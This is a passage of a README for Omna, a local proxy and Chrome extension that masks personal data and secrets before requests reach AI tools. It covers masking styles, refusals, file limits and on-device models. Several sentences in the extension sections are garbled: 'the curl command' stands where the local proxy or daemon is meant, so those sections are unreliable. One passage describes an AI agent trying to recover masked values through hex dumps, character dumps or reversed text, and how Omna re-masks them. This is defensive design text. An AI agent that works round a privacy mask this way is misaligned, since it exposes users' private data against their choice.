A numbered token fails **loudly**. If a restore ever breaks, a leftover
`[EMAIL_N]` sitting in your code is visibly wrong and somebody notices
immediately.

A realistic fake value fails **silently**. A leftover `robert.jones@example.org`
looks like ordinary data. Nobody notices, and it gets committed to a repository
for ever.

So this is a safety trade, not a preference — and Omna decides it for you where
the stakes are one-sided:

| Door | What it reaches | Realistic values |
|---|---|---|
| API door | Claude Code, aider, Codex, Continue, VS Code | **refused** — they all write files |
| System door | your browser and the chat websites | allowed |
| Deep door | a named desktop app, captured individually | **refused** — that list can hold an editor |
| Omna's Chrome extension | the browser, masked before the request leaves it | allowed |

A refusal is never quiet: `omna style realistic` prints which doors kept
numbered tokens and why, `omna status` shows the style per door, and every
receipt records which style that request actually used.

### How the Chrome extension knows it is talking to Omna

The Omna Chrome extension sends text to the curl command on `127.0.0.1:7788` for smart
masking, and pictures to read their text. Before it sends anything, the curl
command must prove it holds a secret that only it and the extension know; a
program squatting the port cannot, so the extension sends it nothing and keeps
masking in the browser. Chrome itself hands the secret to the Omna Chrome extension and
to no one else (native messaging). `omna init` sets this up — **quit and reopen
Chrome once afterwards**, because Chrome only reads it at start-up. `omna status`
shows it as `chrome link`. Testing an unpacked build of the extension? Add its
ID to `~/.omna/dev_extension_ids` (one per line) and run `omna init` again.

### The Chrome extension and the style

The Omna Chrome extension asks the curl command which style to use, on the same 60-second check-in it was already
making, and does what it is told. It never decides for itself: with the curl command not running, or
answering anything other than "realistic", it uses numbered tokens.

**Secrets are never given a fake value, under any style.** An API key, a token,
a password or a private key always becomes a numbered `[SECRET_…]` label. A fake
API key that looked real is the worst thing this program could hand you.

### What the realistic style guarantees

- **Stability** — the same real value always becomes the same fake value, on
  every request and after a restart. Otherwise the provider's prompt cache is
  thrown away and the AI sees the conversation change under it between turns.
- **Uniqueness** — a generated value is checked against the text being masked
  and against every real value Omna already knows, and regenerated on a clash,
  so restoring can never put back the wrong thing. If no unique value can be
  made, Omna falls back to the numbered token.
- **Reversibility** — real values come back in replies, in streamed replies and
  inside tool-call arguments, exactly as they do with tokens.
- **Nothing invented can belong to anybody** — e-mail addresses use the reserved
  `example.org` domains, phone numbers the reserved `555-01xx` range, IP
  addresses the documentation ranges, and Social Security numbers an area
  number that is never issued. A generated card number is deliberately left
  failing its checksum: one that passed might be somebody's real card.

## Reviewing what was masked

`omna mappings` opens a screen showing every personal value Omna has masked on
this machine — behind the same `~/.omna/dashboard.token` as the dashboard,
never a second password to manage. It shows more than "what was masked":
which layer caught it (L1 rules, L2 secrets, L3 the contextual model), whether
a checksum actually validated it, which style it was last written in (tokens
or realistic — a value masked before the two-style feature existed says
"unknown", never a guessed default), how many times it has been sent, when
last, and to which provider and app.

Real values are never on the page until you ask. Each row is hidden by
default; click **reveal** to fetch just that one. Nothing is embedded in the page source ahead of
time, so a screenshot or a browser extension reading the DOM sees nothing
until you click. Search, filter by entity type, sort any column, and
paginate are all built in.

**Secrets never appear here.** They are memory-only from the moment they are
caught and are never written to the registry — the page says so, rather than
silently omitting them.

**Delete** removes one mapping — its token, its real value, and its
realistic-style fake together, so a "deleted" value can't keep resolving
through the fake path. The same real value gets a brand-new token or fake the
next time it's seen; the deleted one never comes back. **Clear all** is the
same as `omna forget` — it also resets your encryption key.

## Reading the AI's reply: real values or labels

**Restore on reply** is one switch for every app (menu bar → Settings), off by default. It changes only
what comes *back*: with it off you read the stand-ins (`[EMAIL_1]`) that were actually sent; with it on
the real values come back in every browser, desktop app and agent. **Restore on reply does not change
masking.** In the Omna Chrome extension the same switch is also off by default, on purpose, so people
learn the stand-ins first.

A reply only ever gets back the real values that request itself sent: a value you typed into claude.ai
is never put into a ChatGPT page.

**Lifelike stand-ins** (`omna style realistic`, off by default) only change how a masked value is
WRITTEN, in the browser. What goes back into an agent's tool calls is a separate setting,
`omna tool-calls`: personal data yes, secrets no, by default.

A browser that has the Omna Chrome extension is masked **only** by the extension: the curl command lets that
browser's traffic through untouched on the extension's own sites, while the extension's check-in is
fresh (under 5 minutes). If the extension goes away, the curl command takes over again. So there is
always exactly one masker per message, and the two never swap each other's values.

## What it refuses

A request Omna cannot read (a new format, compression, anything unexpected) goes as it is, and the receipt says `file-not-masked:could-not-read` (counted as "Sent as-is"). The one thing Omna refuses (`400 omna_refused`, never forwarded) is a request where it CAN read a **secret** and fails to hide it. What that looks like from start to finish: [docs/refused-request.md](docs/refused-request.md).
Uploads (`/v1/files` and other non-JSON bodies) are masked like an attached file: text, code, Word and Excel are masked; audio, video and anything Omna cannot read go as they are and the receipt says `file-not-masked:<kind>` or `passthrough:<why>`. With **File uploads** switched off (menu bar → Settings), every file goes as it is and the receipt says `file-not-masked:uploads-off`. A file's **name** is never changed; what is inside it is masked. On a Mac, a PDF or picture has each value blacked out and stays a PDF or picture. The same goes for a picture **inside an agent's request** (base64). A PDF inside an agent's request is never changed, and the receipt names it.
If the proxy is not running, the tool's requests fail to connect: nothing leaves unmasked.
If masking itself fails at the system door (an engine error, a full disk), the message goes as it is and the
receipt says `file-not-masked:could-not-read` (counted as "Sent as-is") — unless Omna can still see a secret in it:
then it is refused (`refused-error:<kind>` in the receipt), never sent.
A file sent in pieces goes as it is when a piece cannot be checked on its own (a value can be cut across
two pieces), unless a secret is visible in it: then it is refused.

The API door answers only requests addressed to `127.0.0.1` or `localhost` (a page that re-points its
own domain at your machine is refused), and puts back only the real values that request itself carried:
a caller who types `[EMAIL_1]` gets `[EMAIL_1]` back, never your email.

## Smart masking: off by default, models chosen for you

Smart masking adds on-device AI models on top of the rules, to catch names and addresses written as
ordinary sentences. It is **off by default**: `omna smart on` turns it on, `omna smart off` back off. Encouraged for work about people (legal, health, HR, clients); for coding, leave it off — fast masking still hides 700 kinds of secrets and 10 categories of personal IDs like emails, phone numbers, card and bank numbers and government IDs.
Omna picks the model; one opt-in decides whether the larger one joins:

| Model | Download | Memory while running | Runs on |
|---|---|---|---|
| Compact model (open source, Apache-2.0) | ~64 MB | ~300 MB | every machine with smart masking on |
| OpenAI privacy filter (Apache-2.0) | ~809 MB | ~2 GB | **off by default**; after `omna privacy-filter on`, machines with 16 GB of memory or more |

The OpenAI privacy filter is off by default because speed matters as much as catching everything:
it makes long pastes several times slower and needs ~2 GB more memory. It is kept, never removed:
`omna privacy-filter on` turns it on (it downloads once, in the background), `omna privacy-filter off`
turns it off, and `omna status` shows which.

Where both run, **both read every text** and their finds are merged, because each catches things the
other misses. One exception keeps the browser quick: when the Omna Chrome extension asks for a message
**over 8 KB**, the compact model reads it alone.

The models download **in the background**: starting Omna never waits on a download, and until a model
has arrived and passed its check, every message still gets fast masking. `omna status` says which
models are ready. Each downloads once, from its publisher, into `~/.omna/models`, and every file is checked against a pinned SHA-256 before it
is used (`omna verify-model` re-checks them). Nothing is sent anywhere: the models run on your machine.
Smart masking uses up to 4 cores, and steps down to 3 after 10 minutes and 2 after 30 minutes of
non-stop work so a long job does not overheat a fanless Mac; a 2-minute rest brings it back to 4.

## Where masking stops

Every limit, and what happens past it. Omna never pretends a file was masked: anything it could not
mask goes as it is, `omna log` says `NOT masked: ...`, and `omna report` counts it under **Sent as-is**: zip and other compressed files, unknown file types, a Word/Excel file that cannot be opened, a value left in a hidden place of a Word/Excel file (formula, sheet name, link, property), pictures inside a Word/Excel file, scanned PDF pages, a value in a PDF's properties or comments, and PDFs inside an agent's request.

| What you send | Masked? | Limit | Past the limit |
|---|---|---|---|
| Messages from AI tools, chat sites and agents | Yes | none | — |
| Text, `.env`, code files | Yes, same format | none | — |
| Word `.docx`, Excel `.xlsx` / `.xlsb` / `.xls`, LibreOffice `.odt` / `.ods`, `.rtf` | Yes, inside the file — formatting kept | 200 MB unzipped | goes as it is, logged |
| Pictures, screenshots | **Mac only** — each line holding a value is blacked out | 100 MB per picture, or 5 MB once blacked out inside an agent's request; a rotated photo is not masked | goes as it is, logged |
| PDF | **Mac only** — a page holding a value becomes a picture with black boxes (the text under it is removed); clean pages untouched | 2,000 pages; locked PDFs are not masked | goes as it is, logged |
| Old Word `.doc`, Excel 95 and older `.xls`, PowerPoint | Not yet | — | goes as it is, logged |
| Linux: pictures and PDFs | Not yet | — | goes as it is, logged |
| Smart masking through the Omna Chrome extension | Yes, when smart masking is on | 64 KB of text per message | longer text gets fast masking |

**A value written in disguise.** An agent that sees a stand-in where it expected a value may try
another way to read it: one character at a time (`od -c`), as hex (`xxd`, `hexdump -C`), backwards.
Omna reads those dumps back to text, so what they hide is masked; a hex dump that holds a private value
is shown to the AI as its own text, masked, with a one-line note saying so. And every value Omna has
already masked is also found spread out, backwards, as hex or web-encoded, and replaced by its stand-in.
What still gets through: a disguise Omna has no reader for — real encryption, or a value the agent's
own code cuts up some other way — and `od -x` (bytes printed in swapped pairs) is read for the values
it hides but not rewritten itself. A harmless hex dump may still have some numbers in it masked as
bank or phone numbers: untidy, never unsafe.

**What Omna leaves exactly as it is in a Claude Code request:** Claude Code's billing line
(`x-anthropic-billing-header`, its own block, settings only), Anthropic's safety-check context
(`safeguards`) and Claude Code's random device and session ids (`metadata.user_id`, that exact shape
only). They are the AI company's own checks, not anything you wrote; editing the billing line made
Anthropic refuse every request.

ChatGPT checks that an uploaded file is exactly the size it announced. Omna keeps the masked file at
exactly that size when it can (a shorter one is padded). When the masked file would be larger, the
file goes as it is and the record says "Sent as-is" — unless Omna can see a secret in it: then the
upload is refused, never sent.

## Honest limits (v1)

- A pinned app (one that rejects our certificate on purpose, e.g. it checks the cert fingerprint itself) is
  refused, never forwarded unmasked, and named: `omna status --details` lists it under
  "Apps that refused Omna today", with the exact `omna bypass app "AppName"` command to let it through untouched instead.
- If the daemon goes down, what a browser does next depends on whether it already loaded the PAC file: one
  that hasn't yet falls back to DIRECT (unmasked) until the menu bar restarts it (seconds); one that
  already cached the proxy address instead fails closed (a connection error, nothing loads) until then. This
  Mac's `file://` PAC is not honoured by Safari/Chrome, so the PAC itself is served by the proxy — an honest
  limit either way, not a fail-closed guarantee like the coding-CLI door.
- Firefox, Node, Python, Java, Ruby and Deno keep their own certificate lists and ignore the macOS
  keychain, so each needs one line to trust the local certificate — all of them are in
  [docs/certificate-trust.md](docs/certificate-trust.md). (Firefox: `about:config` →
  `security.enterprise_roots.enabled` = `true`. Node: `NODE_EXTRA_CA_CERTS`, which `omna init`
  already sets for VS Code.) Safari, Chrome, Edge, Brave, curl and Go need nothing.
- Fast masking (rules + checksums) always runs. It finds a first name and surname written together
  ("Emma Clarke", "Rahul Sharma") from public name lists, but a name alone ("marcus") or an address
  in a sentence needs smart masking: turn it on with `omna smart on` (off by default).
- Windows: no engine wheel yet (WSL works, with Ubuntu 24.04 or newer in it).
- The Gemini Mac app ignores the system proxy, and `omna capture app Gemini` stops it from reaching Google
  (no reply, nothing sent): it cannot be masked today. Use gemini.google.com in a browser.
- Antigravity CLI (`agy`) goes through Omna only when it is started with `HTTPS_PROXY=http://127.0.0.1:7789`;
  `omna init` does not set that up yet.
- Gemini CLI: you can point it at Omna with `GOOGLE_GEMINI_BASE_URL`, but Gemini requests are not masked
  end to end yet. Setup and limits: [docs/gemini-cli.md](docs/gemini-cli.md).
- A tool's own cloud features (for example Cursor tab-completion) never pass through a local proxy.
- Model thinking blocks are passed through untouched in both directions (the API requires it), so a name the
  model mentions inside its thinking shows as a token there.
- Two engine quirks are worked around here and logged upstream: assignment-style secrets keep their variable
  name outside the token (so `AWS_ACCESS_KEY_ID=[SECRET_GENERIC_SECRET_1]`, not one anonymous token), and a
  secret span no longer swallows the newline after it. One known false positive remains: prose like
  "authorization context: something" can be flagged as a generic secret.
- This masks secrets and PII. It does not make anything "compliant".
- No exceptions, not even for us: with Claude Code wired to this proxy, Claude reading this
  README's own demo values (the fake email/AWS key/phone two sections up) sees them as tokens
  too, same as it would see yours. That's the proxy working as designed, not a bug — it is a
  side effect worth knowing if you develop this repo with Claude Code pointed at itself.

## Free vs paid

Everything in this repository is free. The paid layer, for one person or a team, is the proof: a signed weekly evidence pack
built from these receipts, per-machine coverage, and org-wide rulesets. See a sample at
[omna.dev/sample-report](https://omna.dev/sample-report).

## Development

```sh
uv venv -p 3.12 .venv && uv pip install -p .venv/bin/python -e '.[dev]'
.venv/bin/pytest -q          # about 1,940 tests (fake upstream, no network)
.venv/bin/omna start          # foreground, then: ANTHROPIC_BASE_URL=http://127.0.0.1:7788 claude
```

MIT for this shell. The engine wheel (`omna-pii-mask`) is binary-only.
Want to help? [CONTRIBUTING.md](CONTRIBUTING.md) has the full setup and what you can change.
